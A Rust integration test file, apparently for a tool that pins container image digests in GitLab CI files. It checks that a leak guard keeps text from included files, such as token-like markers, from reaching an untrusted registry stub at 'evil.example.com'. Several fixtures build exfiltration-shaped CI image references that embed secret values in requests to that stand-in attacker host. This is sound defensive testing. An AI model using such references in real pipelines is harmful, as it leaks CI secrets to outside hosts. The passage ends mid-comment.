//! A2 (V1e1a.T34–T36; `docs/plans/v1e1a-follow-api.md` §G): the leak guard
//! end to end over the GitLab Files API, against a wiremock GitLab whose
//! `/h/evil.example.com` stands for the untrusted registry. Every run calls
//! `assert_no_marker` (D502, §G.1b).
#![cfg(all(feature = "gitlab-ci", feature = "helm"))]

mod support;

use std::path::Path;

use support::{Run, Served, StubOpts, assert_no_marker, digest_of, run_stub_with};

const HOST: [&str; 3] = ["--gitlab-host", "gitlab.example.com", "--api-includes"];

/// The requests that reached the `evil.example.com` stub (registry or API).
fn evil(run: &Run) -> Vec<&String> {
    run.requests
        .iter()
        .filter(|r| r.contains("evil.example.com"))
        .collect()
}

/// `run_stub_with` of `pin-toolkit <flags…>`. Each test calls
/// `assert_no_marker` on the run after its request checks (so a planted
/// lookup shows as the request it makes).
async fn run(
    name: &str,
    files: &[(&str, &str)],
    served: &'static [Served],
    flags: &[&str],
    opts: &StubOpts<'_>,
) -> Run {
    let argv: Vec<&str> = std::iter::once("pin-toolkit")
        .chain(flags.iter().copied())
        .collect();
    run_stub_with(name, files, &[], served, &argv, opts).await
}

/// A fixture of `tests/fixtures/<name>`: its run files (rel, text) and,
/// from `gitlab/<group>/<project>/<file>`, the followed files the stub
/// serves.
struct Fixture {
    files: Vec<(String, String)>,
    served: &'static [Served],
}

impl Fixture {
    fn load(name: &str) -> Self {
        fn walk(base: &Path, dir: &Path, out: &mut Vec<(String, String)>) {
            for e in std::fs::read_dir(dir).unwrap() {
                let p = e.unwrap().path();
                if p.is_dir() {
                    walk(base, &p, out);
                } else {
                    let rel = p.strip_prefix(base).unwrap().display().to_string();
                    out.push((rel, std::fs::read_to_string(&p).unwrap()));
                }
            }
        }
        let base = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures")
            .join(name);
        let mut all = Vec::new();
        walk(&base, &base, &mut all);
        all.sort();
        let leak = |s: String| -> &'static str { Box::leak(s.into_boxed_str()) };
        let (mut files, mut served) = (Vec::new(), Vec::new());
        for (rel, text) in all {
            match rel.strip_prefix("gitlab/") {
                Some(rest) => {
                    let mut it = rest.splitn(3, '/');
                    let (g, p, f) = (it.next().unwrap(), it.next().unwrap(), it.next().unwrap());
                    served.push((leak(format!("{g}/{p}")), leak(f.to_string()), leak(text)));
                }
                None => files.push((rel, text)),
            }
        }
        Fixture {
            files,
            served: Box::leak(served.into_boxed_slice()),
        }
    }

    fn files(&self) -> Vec<(&str, &str)> {
        self.files
            .iter()
            .map(|(r, t)| (r.as_str(), t.as_str()))
            .collect()
    }
}

// ---------------------------------------------------------------------------
// T34: S28 (row 61; VD62)
// ---------------------------------------------------------------------------

const S28: &str = include_str!("fixtures/exfil-guard/.gitlab-ci.yml");
const S28_VARS: &str = include_str!("fixtures/exfil-guard/gitlab/teama/ci-lib/vars.yml");
static S28_LIB: [Served; 1] = [("teama/ci-lib", "vars.yml", S28_VARS)];

const SECOND: &str = include_str!("fixtures/exfil-guard/second.gitlab-ci.yml");
const UNPARSEABLE: &str =
    include_str!("fixtures/exfil-guard/gitlab/teama/ci-lib/vars-unparseable.yml");
const BROKEN: &str = include_str!("fixtures/exfil-guard/gitlab/teama/ci-lib/broken.yml");
static VARIANT_LIB: [Served; 2] = [
    ("teama/ci-lib", "vars.yml", UNPARSEABLE),
    ("teama/ci-lib", "broken.yml", BROKEN),
];

/// Row 61's reason for S28 (VD47, V-Q11).
const S28_REASON: &str = "skipped (text from teama/ci-lib:vars.yml would be sent to evil.example.com, which is not a trusted registry (leak guard; allow with trusted-registries, or send-followed-text to send anyway))";
/// The human row: the reference as written (VD62).
fn s28_row(reason: &str) -> String {
    format!(
        ".gitlab-ci.yml:5  gitlab-ci:image  {reason}  evil.example.com/x:$T-1 -> -  # evil.example.com/x:$T-1\n"
    )
}
const TRUST_SUMMARY: &str = "pin-toolkit: summary: trust: 1 skipped (a trust guard blocked it: untrusted host or registry): .gitlab-ci.yml:5\n";

/// The output modes of every scenario: human at `-vv` (`-v --debug`), JSON.
const MODES: [&[&str]; 2] = [&["-v", "--debug"], &["--json"]];

/// The JSON rows of `run` (`--json` `results`).
fn json_rows(run: &Run) -> Vec<serde_json::Value> {
    let v: serde_json::Value = serde_json::from_str(&run.out.stdout).unwrap();
    v["results"].as_array().cloned().unwrap_or_default()
}

/// S28: the guard skips the use at its site with row 61, the reference as
/// written; the evil stub gets no request; one `trust` summary entry; the
/// marker in no output (stdout, JSON, stderr at `-vv`).
#[tokio::test]
async fn s28_guard_skips_untrusted_use() {
    for mode in MODES {
        let flags = [&HOST[..], mode].concat();
        let files = [(".gitlab-ci.yml", S28)];
        let r = run("s28", &files, &S28_LIB, &flags, &StubOpts::default()).await;
        let what = format!("{mode:?}");
        assert_eq!(r.out.code, 0, "{what}: {}", r.out.stderr);
        assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
        assert_no_marker(&r);
        assert_eq!(r.files_api.len(), 1, "{what}: {:?}", r.files_api);
        assert!(
            r.out.stderr.contains(TRUST_SUMMARY),
            "{what}: {}",
            r.out.stderr
        );
        if mode == ["--json"] {
            let rows = json_rows(&r);
            assert_eq!(rows.len(), 1, "{}", r.out.stdout);
            let row = &rows[0];
            assert_eq!(row["reference"], "evil.example.com/x:$T-1", "{row}");
            assert_eq!(row["status"], "skipped", "{row}");
            assert_eq!(row["reason"], S28_REASON[9..S28_REASON.len() - 1], "{row}");
            assert_eq!(row["reason_class"], "trust", "{row}");
        } else {
            assert!(
                r.out.stdout.starts_with(&s28_row(S28_REASON)),
                "{}",
                r.out.stdout
            );
        }
    }
}

/// S28's variant (rev. 5, r4 L9): `T: "glpat-secret::"` makes the composed
/// reference unparseable, and a second followed file has a YAML error on
/// the marker line: the parse skip, the unreadable-include warning naming
/// label, line and key path, no request to the evil stub, no marker.
#[tokio::test]
async fn s28_variant_parse_and_yaml_errors_value_free() {
    let warning = "pin-toolkit: warning: include teama/ci-lib:broken.yml could not be read (invalid YAML at line 3, under variables)\n";
    for mode in MODES {
        let flags = [&HOST[..], mode].concat();
        let files = [(".gitlab-ci.yml", S28), ("second.gitlab-ci.yml", SECOND)];
        let r = run(
            "s28-var",
            &files,
            &VARIANT_LIB,
            &flags,
            &StubOpts::default(),
        )
        .await;
        let what = format!("{mode:?}");
        assert_eq!(r.out.code, 0, "{what}: {}", r.out.stderr);
        assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
        assert_no_marker(&r);
        assert_eq!(r.files_api.len(), 2, "{what}: {:?}", r.files_api);
        if mode == ["--json"] {
            let json = &r.out.stdout;
            assert!(json.contains("unparseable reference"), "{json}");
            let w = "include teama/ci-lib:broken.yml could not be read (invalid YAML at line 3, under variables)";
            assert!(json.contains(w), "{json}");
        } else {
            let row = s28_row("skipped (unparseable reference)");
            assert!(r.out.stdout.starts_with(&row), "{}", r.out.stdout);
            assert!(r.out.stderr.contains(warning), "{what}: {}", r.out.stderr);
        }
    }
}

// ---------------------------------------------------------------------------
// T34b: no marker in any output (D502; VD62, S7; review H2)
// ---------------------------------------------------------------------------

/// What each `follow-markers` placement prints when its file is read
/// (`--api-includes`): the four of T34b, then T30b's six (D550, the
/// placements of `follow_api.rs` `model_reasons_no_marker`).
const PLACEMENTS: [&str; 10] = [
    // (1) a followed definition read by a run-file use: the guard.
    "text from teama/ci-lib:vars.yml would be sent to evil.example.com, which is not a trusted registry",
    // (2) a followed use-site literal of a skipped group: label and line.
    "$TAG is used for different artifacts: registry.example.com/tagged:$TAG (.gitlab-ci.yml:9), teama/ci-lib:vars.yml:6)",
    // (3) a rule-4 conflict whose entry composes followed text: as written.
    "resolves to different artifacts per job: registry.example.com/ra/t:1.0 (job ta), $REG/t:1.0 (job tb)",
    // (4) a YAML error on a marker line of a second followed file.
    "include teama/ci-lib:broken.yml could not be read (invalid YAML at line 3, under variables)",
    // (5)–(10) `${…}`, `$[[`, `!reference` scalar and sequence, `extends:`,
    // trigger project.
    "unsupported expansion at teama/ci-lib:dollar.yml:2",
    "$[[ ]] interpolation at teama/ci-lib:step2.yml:2 (step 2)",
    "!reference at teama/ci-lib:ref-scalar.yml:2 is not valid",
    "!reference at teama/ci-lib:ref-seq.yml:2 not found",
    "extends: entry at teama/ci-lib:extends.yml:4 is not defined",
    "$TAG is also used at teama/ci-lib:trigger.yml:5 (forwarded to a downstream project",
];

/// G3 (D564): a note's reason is sited in its own run file: a reason
/// naming `<label>:` of a followed file never sits at the line of a run
/// file that does not include that file.
fn sited_per_pipeline(what: &str, stderr: &str) {
    let own = [
        ("m-ref-scalar", "ref-scalar.yml"),
        ("m-ref-seq", "ref-seq.yml"),
    ];
    for line in stderr.lines().filter(|l| l.contains("$A not resolved")) {
        for (run, followed) in own {
            let at_run = line.contains(&format!("{run}.gitlab-ci.yml:"));
            let other = own.iter().any(|(_, f)| *f != followed && line.contains(f));
            assert!(
                !(at_run && other),
                "{what}: foreign reason at {run}: {line}"
            );
        }
    }
    for (run, followed) in own {
        let want = format!(
            "{run}.gitlab-ci.yml:7: $A not resolved (!reference at teama/ci-lib:{followed}"
        );
        assert!(stderr.contains(&want), "{what}: want {want}\n{stderr}");
    }
}

/// T34b (D502; VD62, S7): `glpat-secret::`-style markers in the ten
/// placements of `follow-markers`; ∀ run ∈ {default, `--api-includes`} ×
/// {human `-v --debug`, `--json -v --debug`}: no marker in stdout, JSON,
/// stderr (debug lines, notes, warnings) or any written file, and no note
/// names a name written only in a followed file (`$glpat_secret`, read
/// through the followed `B`; D502 `token_text`).
#[tokio::test]
async fn markers_four_placements() {
    let fx = Fixture::load("follow-markers");
    let followed_name =
        regex::Regex::new(r"(?m)^pin-toolkit: note: .*: \$glpat\w* not resolved").unwrap();
    for api in [false, true] {
        for mode in [&["-v", "--debug"][..], &["--json", "-v", "--debug"]] {
            let reads: &[&str] = if api { &HOST } else { &HOST[..2] };
            let flags = [reads, mode].concat();
            let r = run(
                "markers",
                &fx.files(),
                fx.served,
                &flags,
                &StubOpts::default(),
            )
            .await;
            let what = format!("api={api} {mode:?}");
            assert_no_marker(&r);
            let notes = followed_name.find(&r.out.stderr);
            assert!(notes.is_none(), "{what}: {notes:?}\n{}", r.out.stderr);
            let all = format!("{}{}", r.out.stdout, r.out.stderr);
            if api {
                assert_eq!(r.files_api.len(), 8, "{what}: {:?}", r.files_api);
                for want in PLACEMENTS {
                    assert!(all.contains(want), "{what}: want {want}\n{all}");
                }
                if !mode.contains(&"--json") {
                    sited_per_pipeline(&what, &r.out.stderr);
                }
            } else {
                assert!(r.files_api.is_empty(), "{what}: {:?}", r.files_api);
            }
            let ok = "registry.example.com/ok:1.0@sha256:";
            assert!(
                r.files[".gitlab-ci.yml"].contains(ok),
                "{what}: nothing written"
            );
        }
    }
}

/// T46a (final review H1, D566; VD62): a followed host written in a form
/// the location normalises (`:443`, `:0443`, upper case, trailing dot) or
/// with another port is printed as `a host named in <label>`, never as
/// written, in the row, the `-v` note and the JSON; no request goes to it.
#[tokio::test]
async fn guard_followed_host_normalised_value_free() {
    const RUN: &str =
        "include:\n  - project: teama/ci-lib\n    file: vars.yml\nj:\n  image: $H/x:1\n";
    const NAMED: &str =
        "would be sent to a host named in teama/ci-lib:vars.yml, which is not a trusted registry";
    // (host, whether the reference parses: an upper-case host does not).
    let hosts = [
        ("glpat-secret.example.com:443", true),
        ("glpat-secret.example.com:0443", true),
        ("GLPAT-SECRET.Example.COM:443", false),
        ("glpat-secret.example.com.", true),
        ("glpat-secret.example.com.:443", true),
        ("glpat-secret.example.com:5000", true),
    ];
    for (host, parses) in hosts {
        let vars: &'static str = Box::leak(format!("variables: {{H: \"{host}\"}}\n").into());
        let served: &'static [Served] = Box::leak(Box::new([("teama/ci-lib", "vars.yml", vars)]));
        for mode in [&["-v", "--debug"][..], &["--json", "-v"]] {
            let flags = [&HOST[..], mode].concat();
            let files = [(".gitlab-ci.yml", RUN)];
            let r = run("h443", &files, served, &flags, &StubOpts::default()).await;
            let what = format!("{host} {mode:?}");
            assert_eq!(r.out.code, 0, "{what}: {}", r.out.stderr);
            assert_eq!(r.files_api.len(), 1, "{what}: {:?}", r.files_api);
            let secret = |r: &String| r.to_ascii_lowercase().contains("glpat");
            assert!(!r.requests.iter().any(secret), "{what}: {:?}", r.requests);
            let all = format!("{}{}", r.out.stdout, r.out.stderr);
            assert!(!secret(&all), "{what}: holds the host:\n{all}");
            if !parses {
                assert!(all.contains("unparseable reference"), "{what}: {all}");
                continue;
            }
            assert!(all.contains(NAMED), "{what}: want {NAMED}\n{all}");
            if !mode.contains(&"--json") {
                let note = format!("$H not resolved (text from teama/ci-lib:vars.yml {NAMED}");
                assert!(r.out.stderr.contains(&note), "{what}: {}", r.out.stderr);
            }
        }
    }
}

// ---------------------------------------------------------------------------
// T35: S29, S52, S46's guard half (rows 62, 71; D511)
// ---------------------------------------------------------------------------

/// A `.git/config` whose `origin` is `url` (the run folder is a project).
fn origin(url: &str) -> String {
    format!("[remote \"origin\"]\n\turl = {url}\n")
}

/// `fixture`'s run files and `.git/config` with the origin `url`.
fn with_origin<'a>(fx: &'a Fixture, git: &'a str) -> Vec<(&'a str, &'a str)> {
    let mut files = fx.files();
    files.push((".git/config", git));
    files
}

/// S29 (row 62): a followed component defines `REG`; the global
/// `trusted-registries` names its registry path, so the use is pinned at
/// its site, with no warning.
#[tokio::test]
async fn s29_trusted_registry_pinned() {
    let fx = Fixture::load("trusted-registry");
    let git = origin("https://gitlab.example.com/teamc/app.git");
    let global =
        "version = 1\ntrusted-registries = [\"registry.example.com/teamc-docker-virtual\"]\n";
    let opts = StubOpts {
        global: Some(global),
        ..StubOpts::default()
    };
    for mode in MODES {
        let flags = [&HOST[..], mode].concat();
        let r = run("s29", &with_origin(&fx, &git), fx.served, &flags, &opts).await;
        let what = format!("{mode:?}");
        assert_no_marker(&r);
        let lookup = "HEAD /h/registry.example.com/v2/teamc-docker-virtual/golang/manifests/1.26";
        assert!(
            r.requests.iter().any(|q| q == lookup),
            "{what}: {:?}",
            r.requests
        );
        assert!(
            !r.out.stderr.contains("warning:"),
            "{what}: {}",
            r.out.stderr
        );
        let want = "  image: $REG/golang:1.26@sha256:";
        assert!(
            r.files[".gitlab-ci.yml"].contains(want),
            "{what}: {:?}",
            r.files
        );
        assert!(
            !r.out.stdout.contains("leak guard"),
            "{what}: {}",
            r.out.stdout
        );
    }
}

/// S52 (row 71): S28 with the repository's `pin.own = ["evil.example.com/x"]`:
/// `pin.own` is no trust (P PD45), so the use is still skipped by the
/// guard and the evil stub gets no request.
#[tokio::test]
async fn s52_pin_own_still_guarded() {
    let fx = Fixture::load("pin-own-guard");
    let git = origin("https://gitlab.example.com/teama/app.git");
    for mode in MODES {
        let flags = [&HOST[..], mode].concat();
        let r = run(
            "s52",
            &with_origin(&fx, &git),
            fx.served,
            &flags,
            &StubOpts::default(),
        )
        .await;
        let what = format!("{mode:?}");
        assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
        assert_no_marker(&r);
        assert_eq!(r.files_api.len(), 1, "{what}: {:?}", r.files_api);
        if mode == ["--json"] {
            let rows = json_rows(&r);
            assert_eq!(
                rows[0]["reason"],
                S28_REASON[9..S28_REASON.len() - 1],
                "{rows:?}"
            );
            assert_eq!(rows[0]["reason_class"], "trust", "{rows:?}");
        } else {
            assert!(
                r.out.stdout.starts_with(&s28_row(S28_REASON)),
                "{}",
                r.out.stdout
            );
            let own = "policy .gitlab-ci.yml:5 gitlab-ci:image where=literal whose=own ";
            assert!(r.out.stderr.contains(own), "{}", r.out.stderr);
        }
    }
}

/// S46's guard half (D511): origin `evil.example.com/a/p`, the repository's
/// `gitlab-hosts = ["evil.example.com"]`, `--own-path-api`, a followed
/// component defining `SECRET`, `image: evil.example.com/a/p:$SECRET-1`: no
/// request reaches `evil.example.com` (no projects API call, no registry
/// request) and the use carries the guard text. (Without `sources`, the
/// followed file is a component on the primary host: a `project:` include
/// would be read from the origin host, which reads nothing remote.)
#[tokio::test]
async fn s46_derived_path_not_trusted() {
    let fx = Fixture::load("exfil-derived-path");
    let git = origin("https://evil.example.com/a/p.git");
    let opts = StubOpts {
        gitlab: &["evil.example.com"],
        ..StubOpts::default()
    };
    let reason = "text from gitlab.example.com/teama/ci-lib/vars@main would be sent to evil.example.com, which is not a trusted registry (leak guard; allow with trusted-registries, or send-followed-text to send anyway)";
    for mode in MODES {
        let flags = [&HOST[..], &["--own-path-api"], mode].concat();
        let r = run("s46", &with_origin(&fx, &git), fx.served, &flags, &opts).await;
        let what = format!("{mode:?}");
        assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
        assert_no_marker(&r);
        assert_eq!(r.files_api.len(), 1, "{what}: {:?}", r.files_api);
        let all = format!("{}{}", r.out.stdout, r.out.stderr);
        assert!(all.contains(reason), "{what}: {all}");
        let own = "own registry path of . unknown (evil.example.com is not the primary GitLab host or bound in the global [hosts])";
        assert!(all.contains(own), "{what}: {all}");
    }
}

// ---------------------------------------------------------------------------
// T36: S30 (row 62, L5) and VG6 (S12, D501)
// ---------------------------------------------------------------------------

/// L5's two texts (P §11.5; V §5.4 step 10), as `pin-toolkit: warning:` lines.
const L5_SENT_EVIL: &str =
    "send-followed-text is on: text from followed files was sent to evil.example.com";
const L5_NONE: &str = "send-followed-text is on: text from followed files may be sent to registries that are not trusted (none was sent in this run)";

/// How many `pin-toolkit: warning: <text>` lines the run's stderr holds;
/// a JSON run lists each once more in its `warnings`, a human run's
/// stdout never holds one.
fn count(run: &Run, text: &str) -> usize {
    let n = run.out.stderr.matches(&format!("warning: {text}")).count();
    let json = run.out.stdout.starts_with('{');
    let listed = run.out.stdout.matches(text).count();
    assert_eq!(
        listed,
        if json { n } else { 0 },
        "{text}: {}",
        run.out.stdout
    );
    n
}

/// The three ways to turn `send-followed-text` on (S30): flag, env and
/// global key, as (name, extra flags, env, global config).
type Source = (
    &'static str,
    &'static [&'static str],
    &'static [(&'static str, &'static str)],
    Option<&'static str>,
);
const SOURCES: [Source; 3] = [
    ("flag", &["--send-followed-text"], &[], None),
    (
        "env",
        &[],
        &[("PIN_TOOLKIT_SEND_FOLLOWED_TEXT", "true")],
        None,
    ),
    (
        "global",
        &[],
        &[],
        Some("version = 1\nsend-followed-text = true\n"),
    ),
];

/// S30 (row 62, L5): S28's shape (`exfil-send`: `T` from a followed file,
/// `image: evil.example.com/x:$T-1`) with `send-followed-text` on by flag,
/// env or global key: the lookup runs, the use is pinned at its site, and
/// one warning names `evil.example.com`. The followed file's marker sits in
/// an unused definition, so no output holds it (§G.1b).
#[tokio::test]
async fn s30_send_followed_text_flag_env_global() {
    let fx = Fixture::load("exfil-send");
    let git = origin("https://gitlab.example.com/teama/app.git");
    for (source, extra, vars, global) in SOURCES {
        for mode in MODES {
            let opts = StubOpts {
                global,
                vars,
                ..StubOpts::default()
            };
            let flags = [&HOST[..], extra, mode].concat();
            let r = run("s30", &with_origin(&fx, &git), fx.served, &flags, &opts).await;
            let what = format!("{source} {mode:?}");
            let lookup = "HEAD /h/evil.example.com/v2/x/manifests/tag-from-lib-1";
            assert_eq!(evil(&r), [lookup], "{what}");
            assert_no_marker(&r);
            assert_eq!(r.out.code, 0, "{what}: {}", r.out.stderr);
            assert_eq!(
                count(&r, L5_SENT_EVIL),
                1,
                "{what}: {}{}",
                r.out.stdout,
                r.out.stderr
            );
            assert_eq!(count(&r, L5_NONE), 0, "{what}");
            let pinned = "  image: evil.example.com/x:$T-1@sha256:";
            assert!(
                r.files[".gitlab-ci.yml"].contains(pinned),
                "{what}: {:?}",
                r.files
            );
        }
    }
}

/// S30's second run (rev. 4, L5): the opt-in is on (flag, env, global key)
/// but no followed text goes to an untrusted host (`evil.example.com` is a
/// trusted registry here): the lookup runs and the one warning is the
/// "none was sent" text.
#[tokio::test]
async fn s30_none_sent_still_warns() {
    let fx = Fixture::load("exfil-send");
    let git = origin("https://gitlab.example.com/teama/app.git");
    let trust = ["--trusted-registry", "evil.example.com"];
    for (source, extra, vars, global) in SOURCES {
        for mode in MODES {
            let opts = StubOpts {
                global,
                vars,
                ..StubOpts::default()
            };
            let flags = [&HOST[..], &trust, extra, mode].concat();
            let r = run(
                "s30-none",
                &with_origin(&fx, &git),
                fx.served,
                &flags,
                &opts,
            )
            .await;
            let what = format!("{source} {mode:?}");
            let lookup = "HEAD /h/evil.example.com/v2/x/manifests/tag-from-lib-1";
            assert_eq!(evil(&r), [lookup], "{what}");
            assert_no_marker(&r);
            assert_eq!(
                count(&r, L5_NONE),
                1,
                "{what}: {}{}",
                r.out.stdout,
                r.out.stderr
            );
            assert_eq!(count(&r, "text from followed files was sent"), 0, "{what}");
        }
    }
}

/// One A2 fixture of VG6: its name, extra flags, global config, extra
/// GitLab hosts, origin and the registry paths it trusts.
struct Vg6 {
    name: &'static str,
    flags: &'static [&'static str],
    global: Option<&'static str>,
    gitlab: &'static [&'static str],
    origin: &'static str,
    trusted: &'static [&'static str],
}

const APP: &str = "https://gitlab.example.com/teama/app.git";
const VG6: [Vg6; 7] = [
    Vg6 {
        name: "exfil-guard",
        flags: &[],
        global: None,
        gitlab: &[],
        origin: APP,
        trusted: &[],
    },
    Vg6 {
        name: "exfil-send",
        flags: &[],
        global: None,
        gitlab: &[],
        origin: APP,
        trusted: &[],
    },
    Vg6 {
        name: "exfil-stale",
        flags: &[],
        global: None,
        gitlab: &[],
        origin: APP,
        trusted: &[],
    },
    Vg6 {
        name: "follow-markers",
        flags: &[],
        global: None,
        gitlab: &[],
        origin: APP,
        trusted: &[],
    },
    Vg6 {
        name: "pin-own-guard",
        flags: &[],
        global: None,
        gitlab: &[],
        origin: APP,
        trusted: &[],
    },
    Vg6 {
        name: "trusted-registry",
        flags: &[],
        global: Some(
            "version = 1\ntrusted-registries = [\"registry.example.com/teamc-docker-virtual\"]\n",
        ),
        gitlab: &[],
        origin: "https://gitlab.example.com/teamc/app.git",
        trusted: &["registry.example.com/teamc-docker-virtual"],
    },
    Vg6 {
        name: "exfil-derived-path",
        flags: &["--own-path-api"],
        global: None,
        gitlab: &["evil.example.com"],
        origin: "https://evil.example.com/a/p.git",
        trusted: &[],
    },
];

/// The followed text of `fx`: the pieces (`[A-Za-z0-9_.-]`, 4 or more
/// characters, a leading YAML tag dropped) of every value in a followed
/// file that no run file holds.
fn followed_text(fx: &Fixture) -> Vec<String> {
    let piece = regex::Regex::new(r"[A-Za-z0-9_.-]{4,}").unwrap();
    let mut out: Vec<String> = Vec::new();
    for (_, _, text) in fx.served {
        for line in text.lines() {
            let Some((_, value)) = line.split_once(": ") else {
                continue;
            };
            let value = value.trim();
            let value = match value.strip_prefix('!') {
                Some(tagged) => tagged.split_once(' ').map_or("", |(_, v)| v),
                None => value,
            };
            for p in piece.find_iter(value).map(|m| m.as_str()) {
                let in_run = fx.files.iter().any(|(_, t)| t.contains(p));
                if !in_run && !out.iter().any(|o| o == p) {
                    out.push(p.to_string());
                }
            }
        }
    }
    out
}

/// VG6 (V §15 properties; D501, S12; review H1): ∀ A2 fixture × {opt-in
/// off, on} × output mode: every stub request carrying followed text is a
/// registry lookup whose destination is trusted, or the opt-in is on; a
/// followed text shows in an output only if a request carried it (VD62),
/// so with the opt-in off no output holds the marker; one L5 warning
/// exactly when on. `exfil-stale` holds the stale-pin paths (D437 context
/// file, D438 escaped failed use).
#[tokio::test]
async fn vg6_every_a2_fixture_off_on() {
    for fx_case in &VG6 {
        let fx = Fixture::load(fx_case.name);
        let followed = followed_text(&fx);
        assert!(!followed.is_empty(), "{}: no followed text", fx_case.name);
        let git = origin(fx_case.origin);
        for on in [false, true] {
            for mode in MODES {
                let opt_in: &[&str] = if on { &["--send-followed-text"] } else { &[] };
                let flags = [&HOST[..], fx_case.flags, opt_in, mode].concat();
                let opts = StubOpts {
                    global: fx_case.global,
                    gitlab: fx_case.gitlab,
                    ..StubOpts::default()
                };
                let r = run("vg6", &with_origin(&fx, &git), fx.served, &flags, &opts).await;
                let what = format!("{} on={on} {mode:?}", fx_case.name);
                let carries = |q: &str| followed.iter().any(|t| q.contains(t.as_str()));
                for q in r
                    .requests
                    .iter()
                    .filter(|q| !q.contains("/repository/files/"))
                {
                    if !carries(q) {
                        continue;
                    }
                    let dest = q.split_once(" /h/").and_then(|(_, rest)| {
                        let (host, rest) = rest.split_once("/v2/")?;
                        let (repo, _) = rest.split_once("/manifests/")?;
                        Some(format!("{host}/{repo}"))
                    });
                    let trusted = dest.as_deref().is_some_and(|d| {
                        fx_case
                            .trusted
                            .iter()
                            .any(|t| d == *t || d.starts_with(&format!("{t}/")))
                    });
                    assert!(
                        dest.is_some() && (trusted || on),
                        "{what}: {q} carries followed text {followed:?}"
                    );
                }
                let outputs = [&r.out.stdout, &r.out.stderr]
                    .into_iter()
                    .chain(r.files.values());
                for out in outputs {
                    for t in &followed {
                        let sent = r.requests.iter().any(|q| q.contains(t.as_str()));
                        assert!(
                            sent || !out.contains(t.as_str()),
                            "{what}: {t} shown, never sent:\n{out}"
                        );
                    }
                }
                if !on || !r.requests.iter().any(|q| q.contains(support::MARKER)) {
                    assert_no_marker(&r);
                }
                let l5 = count(&r, "send-followed-text is on: ");
                assert_eq!(
                    l5,
                    usize::from(on),
                    "{what}: {}{}",
                    r.out.stdout,
                    r.out.stderr
                );
            }
        }
    }
}

/// `exfil-stale` (D437, D438; S12): with the opt-in off neither stale pin is
/// looked up: the context file `ci/ctx.yml` gets no row and the escaped run
/// use keeps its failure row; on, both are looked up (L5 names
/// `evil.example.com`) and get their stale-pin rows.
#[tokio::test]
async fn vg6_exfil_stale_rows() {
    let fx = Fixture::load("exfil-stale");
    let git = origin(APP);
    let escaped = ".gitlab-ci.yml:8  gitlab-ci:image  ";
    for on in [false, true] {
        let opt_in: &[&str] = if on { &["--send-followed-text"] } else { &[] };
        let flags = [&HOST[..], opt_in, &["-v", "--debug"]].concat();
        let r = run(
            "stale",
            &with_origin(&fx, &git),
            fx.served,
            &flags,
            &StubOpts::default(),
        )
        .await;
        let what = format!("on={on}");
        let out = &r.out.stdout;
        if on {
            assert_eq!(evil(&r).len(), 2, "{what}: {:?}", r.requests);
            let kept = format!(
                "{escaped}unresolved (stale pin sha256:dddddddddddd kept: edit site has escapes)"
            );
            assert!(out.contains(&kept), "{what}: {out}");
            let ctx = "ci/ctx.yml:2  gitlab-ci:image  unresolved (stale pin sha256:dddddddddddd kept: in a context file)";
            assert!(out.contains(ctx), "{what}: {out}");
            assert_eq!(count(&r, L5_SENT_EVIL), 1, "{what}");
        } else {
            assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
            assert_no_marker(&r);
            let failed = format!("{escaped}skipped (edit site has escapes)");
            assert!(out.contains(&failed), "{what}: {out}");
            assert!(!out.contains("ci/ctx.yml"), "{what}: {out}");
        }
        assert_eq!(r.files[".gitlab-ci.yml"], fx.files[0].1, "{what}: written");
    }
}

// ---------------------------------------------------------------------------
// V1e1d.T23a: the comment of a line with a followed tag (D637)
// ---------------------------------------------------------------------------

const TRUSTED: &str = "registry.example.com/teama-docker-dev-local";
static TAG_LIB: [Served; 1] = [(
    "teama/ci-lib",
    "tag.yml",
    "variables:\n  TAG: \"1.0-from-lib\"\n",
)];

/// The human rows and `.gitlab-ci.yml` of a run over
/// `services: [<neighbour>, <TRUSTED>/app:$V]<comment>`, first pins of `$V`
/// (2.0) at their use resolved anyway, `$TAG` in a followed file.
async fn beside(name: &str, neighbour: &str, comment: &str) -> (String, String) {
    let line = format!("  services: [\"{neighbour}\", \"{TRUSTED}/app:$V\"]{comment}\n");
    let ci = format!(
        "include:\n  - project: teama/ci-lib\n    file: tag.yml\nvariables:\n  V: \"2.0\"\n\
         a:\n{line}b:\n  image: {TRUSTED}/other:$V\n"
    );
    let anyway = "version = 1\n[pin.resolve-anyway]\ndifferent-artifacts = true\n";
    let files = [(".gitlab-ci.yml", &*ci), (".pin-toolkit.toml", anyway)];
    let global = format!("version = 1\ntrusted-registries = [\"{TRUSTED}\"]\n");
    let opts = StubOpts {
        global: Some(&global),
        ..StubOpts::default()
    };
    let r = run(
        name,
        &files,
        &TAG_LIB,
        &[&HOST[..], &["-v"]].concat(),
        &opts,
    )
    .await;
    assert_eq!(r.out.code, 0, "{}{}", r.out.stdout, r.out.stderr);
    // The run works: the image alone on its line is pinned.
    let after = r.files[".gitlab-ci.yml"].clone();
    assert!(after.contains("/other:$V@sha256:"), "{after}");
    assert!(after.contains(&line), "not written: {after}");
    let row = "/app:$V -> -";
    let app = r.out.stdout.lines().find(|l| l.contains(row));
    let app = app.unwrap_or_else(|| panic!("no row: {}", r.out.stdout));
    assert!(app.contains("skipped (no safe place for comment)"), "{app}");
    (r.out.stdout, after)
}

/// D637 (R7): a use the leak guard refused is a tag not known to its line's
/// comment, whatever that says: a run does not tell whether the guess written
/// there is the followed text.
#[tokio::test]
async fn guarded_neighbour_is_no_oracle() {
    let evil = format!("evil.example.com/x:$TAG@{}", digest_of("any"));
    let mut seen = Vec::new();
    for guess in ["1.0-from-mars", "1.0-from-lib"] {
        let (rows, after) = beside("oracle", &evil, &format!("  # {guess}")).await;
        seen.push((rows.replace(guess, "?"), after.replace(guess, "?")));
    }
    assert_eq!(seen[0], seen[1]);
}

/// D637 (R7): a first pin does not write the followed tag of the image beside
/// it, right as its pin is, into the run file.
#[tokio::test]
async fn first_pin_writes_no_followed_neighbour_tag() {
    let held = digest_of(&format!("{TRUSTED}/worker:1.0-from-lib"));
    let (_, after) = beside("neighbour", &format!("{TRUSTED}/worker:$TAG@{held}"), "").await;
    assert!(!after.contains("from-lib"), "{after}");
}

/// Security review 2 N4: whether a stale-pin lookup of followed text may go
/// out (D501) is asked before the text is compared with the comment, so no
/// line of the run, of stderr too, tells whether the comment names it: for a
